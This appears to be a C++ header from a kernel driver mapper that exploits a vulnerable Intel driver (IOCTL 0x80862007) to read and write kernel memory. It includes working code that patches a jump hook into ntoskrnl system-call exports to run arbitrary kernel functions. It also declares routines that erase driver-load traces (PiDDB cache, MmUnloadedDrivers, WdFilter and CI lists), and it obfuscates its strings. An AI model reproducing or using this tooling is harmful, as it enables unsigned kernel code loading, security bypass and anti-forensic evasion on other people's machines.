#pragma once
#include <algorithm>
#include <cstdint>
#include <cstdlib>
#include <ctime>
#include <cstring>
#include <cwctype>
#include <fstream>
#include <iostream>
#include <memory>
#include <random>
#include <string>
#include <type_traits>
#include <vector>
#include <windows.h>

#include <protection/sk_crypt.hxx>

#include <nt/nt.hxx>
#include <resource/resource.hxx>
#include <framework/util/util.hxx>
#include <intel/service/service.hxx>

typedef struct _COPY_MEMORY_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t source;
	uint64_t destination;
	uint64_t length;
} COPY_MEMORY_BUFFER_INFO, *PCOPY_MEMORY_BUFFER_INFO;

typedef struct _FILL_MEMORY_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved1;
	uint32_t value;
	uint32_t reserved2;
	uint64_t destination;
	uint64_t length;
} FILL_MEMORY_BUFFER_INFO, *PFILL_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t return_physical_address;
	uint64_t address_to_translate;
} GET_PHYS_ADDRESS_BUFFER_INFO, *PGET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t return_value;
	uint64_t return_virtual_address;
	uint64_t physical_address_to_map;
	uint32_t size;
} MAP_IO_SPACE_BUFFER_INFO, *PMAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved1;
	uint64_t reserved2;
	uint64_t virt_address;
	uint64_t reserved3;
	uint32_t number_of_bytes;
} UNMAP_IO_SPACE_BUFFER_INFO, *PUNMAP_IO_SPACE_BUFFER_INFO;

namespace intel_driver
{
#ifndef INTEL_SKIP_NAL_IODELETE
#define INTEL_SKIP_NAL_IODELETE 1
#endif

	constexpr ULONG32 ioctl_code = 0x80862007;
	extern HANDLE h_device;
	extern ULONG64 ntoskrnl_address;
	extern std::string cached_driver_name;

	std::wstring get_driver_name_w( );
	std::wstring get_temp_path( );
	std::wstring get_driver_path( );
	bool is_running( );
	bool unload_stale_vulnerable_driver( );
	uint64_t get_kernel_module_address( const std::string& module_name );
	bool mem_copy( uint64_t destination, uint64_t source, uint64_t size );
	bool set_memory( uint64_t address, uint32_t value, uint64_t size );
	bool get_physical_address( uint64_t address, uint64_t* out_physical_address );
	uint64_t map_io_space( uint64_t physical_address, uint32_t size );
	bool unmap_io_space( uint64_t address, uint32_t size );
	bool read_memory( uint64_t address, void* buffer, uint64_t size );
	bool write_memory( uint64_t address, void* buffer, uint64_t size );
	bool write_to_readonly_memory( uint64_t address, void* buffer, uint32_t size );
	PVOID resolve_relative_address( _In_ PVOID instruction_pointer, _In_ ULONG offset, _In_ ULONG instruction_size );
	uint64_t get_kernel_module_export( uint64_t kernel_module_base, const std::string& function_name );

	template < typename T, typename... A >
	bool call_kfc( T* out_result, uint64_t kernel_function_address, const A... arguments )
	{
		constexpr auto call_void = std::is_same_v< T, void >;
		static_assert( sizeof...( A ) <= 4, "CallKernelFunction: Too many arguments, CallKernelFunction only can be called with 4 or less arguments" );

		if constexpr ( !call_void )
		{
			if ( !out_result )
				return false;
		}
		else
			UNREFERENCED_PARAMETER( out_result );

		if ( !kernel_function_address )
			return false;

		HMODULE ntdll = GetModuleHandleA( skCrypt( "ntdll.dll" ) );
		if ( ntdll == 0 )
			return false;

		/* Use a known-safe, large export as hook target. Randomizing to small functions
		 * can corrupt adjacent kernel code when patching 12 bytes. */
		static void* nt_stub = nullptr;
		static uint64_t kernel_hook_target = 0;
		static bool hook_resolved = false;
		if ( !hook_resolved )
		{
			hook_resolved = true;
			const char* c1 = skCrypt( "NtQueryIntervalProfile" );
			nt_stub = reinterpret_cast<void*>( GetProcAddress( ntdll, c1 ) );
			if ( nt_stub )
				kernel_hook_target = get_kernel_module_export( ntoskrnl_address, std::string( c1 ) );

			if ( !nt_stub || !kernel_hook_target )
			{
				const char* c2 = skCrypt( "NtShutdownSystem" );
				nt_stub = reinterpret_cast<void*>( GetProcAddress( ntdll, c2 ) );
				if ( nt_stub )
					kernel_hook_target = get_kernel_module_export( ntoskrnl_address, std::string( c2 ) );
				else
					kernel_hook_target = 0;
				/* Export-table scan failed but ntdll has the stub: fall back to
				 * the known RVA of NtShutdownSystem in ntoskrnl (Win11 26200). */
				if ( nt_stub && !kernel_hook_target && ntoskrnl_address )
					kernel_hook_target = ntoskrnl_address + 0x0065EBD0ULL;
			}

			if ( !nt_stub || !kernel_hook_target )
			{
				const char* c3 = skCrypt( "NtAddAtom" );
				nt_stub = reinterpret_cast<void*>( GetProcAddress( ntdll, c3 ) );
				if ( nt_stub )
					kernel_hook_target = get_kernel_module_export( ntoskrnl_address, std::string( c3 ) );
				else
					kernel_hook_target = 0;
				/* Same RVA fallback for NtAddAtom (Win11 26200). */
				if ( nt_stub && !kernel_hook_target && ntoskrnl_address )
					kernel_hook_target = ntoskrnl_address + 0x007DC320ULL;
			}
		}
		if ( !nt_stub || !kernel_hook_target )
		{
			MAPPER_LOG( << skCrypt( "[-] kfc: hook target missing\n" ) );
			return false;
		}

		uint8_t kernel_injected_jmp[12] = { 0x48, 0xB8, 0,0,0,0,0,0,0,0, 0xFF, 0xE0 }; /* mov rax,imm64; jmp rax */
		uint8_t original_kernel_function[12]{};
		*reinterpret_cast<uint64_t*>(&kernel_injected_jmp[2]) = kernel_function_address;

		if ( !read_memory( kernel_hook_target, &original_kernel_function, sizeof( kernel_injected_jmp ) ) )
		{
			MAPPER_LOG( << skCrypt( "[-] kfc: read hook target failed\n" ) );
			return false;
		}

		if ( original_kernel_function[ 0 ] == kernel_injected_jmp[ 0 ] && original_kernel_function[ 1 ] == kernel_injected_jmp[ 1 ] &&
			 original_kernel_function[ sizeof( kernel_injected_jmp ) - 2 ] == kernel_injected_jmp[ sizeof( kernel_injected_jmp ) - 2 ] &&
			 original_kernel_function[ sizeof( kernel_injected_jmp ) - 1 ] == kernel_injected_jmp[ sizeof( kernel_injected_jmp ) - 1 ] )
		{
			MAPPER_LOG( << skCrypt( "[-] kfc: target already hooked\n" ) );
			return false;
		}

		if ( !write_to_readonly_memory( kernel_hook_target, &kernel_injected_jmp, sizeof( kernel_injected_jmp ) ) )
		{
			MAPPER_LOG( << skCrypt( "[-] kfc: write_to_readonly failed\n" ) );
			return false;
		}

		if constexpr ( !call_void )
		{
			using kfc_fn = T( __stdcall* )( A... );
			const auto function = reinterpret_cast< kfc_fn >( nt_stub );
			*out_result = function( arguments... );
		}
		else
		{
			using kfc_fn = void ( __stdcall* )( A... );
			const auto function = reinterpret_cast< kfc_fn >( nt_stub );
			function( arguments... );
		};

		return write_to_readonly_memory( kernel_hook_target, original_kernel_function, sizeof( kernel_injected_jmp ) );
	};

	bool ex_release_resource_lite( PVOID resource );
	bool ex_acquire_resource_exclusive_lite( PVOID resource, BOOLEAN wait );
	BOOLEAN rtl_delete_element_generic_table_avl( PVOID table, PVOID buffer );
	PVOID rtl_lookup_element_generic_table_avl( nt::PRTL_AVL_TABLE table, PVOID buffer );
	PVOID rtl_enumerate_generic_table_without_splaying_avl( nt::PRTL_AVL_TABLE table, PVOID* restart_key );
	BOOLEAN data_compare( const BYTE* data, const BYTE* mask, const char* mask_size );
	uintptr_t find_pattern( uintptr_t address, uintptr_t length, BYTE* mask, const char* mask_size );
	PVOID find_section( const char* section_name, uintptr_t module_pointer, PULONG size );
	uintptr_t find_pattern_kernel( uintptr_t address, uintptr_t length, BYTE* mask, const char* mask_size );
	uintptr_t find_section_kernel( const char* section_name, uintptr_t module_pointer, PULONG size );
	uintptr_t find_pattern_in_section_kernel( const char* section_name, uintptr_t module_pointer, BYTE* mask, const char* mask_size );
	uint64_t mm_allocate_independent_pages_ex( uint32_t size );
	bool mm_free_independent_pages( uint64_t address, uint32_t size );
	BOOLEAN mm_set_page_protection( uint64_t address, uint32_t size, ULONG new_protect );
	ULONG mapper_pool_tag( );
	uint64_t allocate_pool( nt::POOL_TYPE pool_type, uint64_t size );
	uint64_t allocate_pool_ex2( nt::POOL_TYPE pool_type, uint64_t size );
	bool free_pool( uint64_t address );
	bool clear_piddb_cache_table( );
	nt::PiDDBCacheEntry* piddb_lookup_entry( nt::PRTL_AVL_TABLE piddb_cache_table, ULONG timestamp, const wchar_t* name );
	bool clear_piddb_cache_table_lookup( );
	NTSTATUS accquire_debug_privilege( );
	bool clear_hash_bucket_list( );
	bool clear_mm_unloaded_drivers( );
	bool clear_wd_filter_driver_list( );
	bool clear_exp_cov_unloaded_drivers( );
	bool clear_ci_cache_lookaside_list( );
	void cache_trace_cleanup_context( );
	void perform_load_trace_cleanup( bool include_ci_hook = false );
	void perform_trace_cleanup( bool include_ci_hook );
	NTSTATUS unload( );
	NTSTATUS load( bool log_success = true );
};
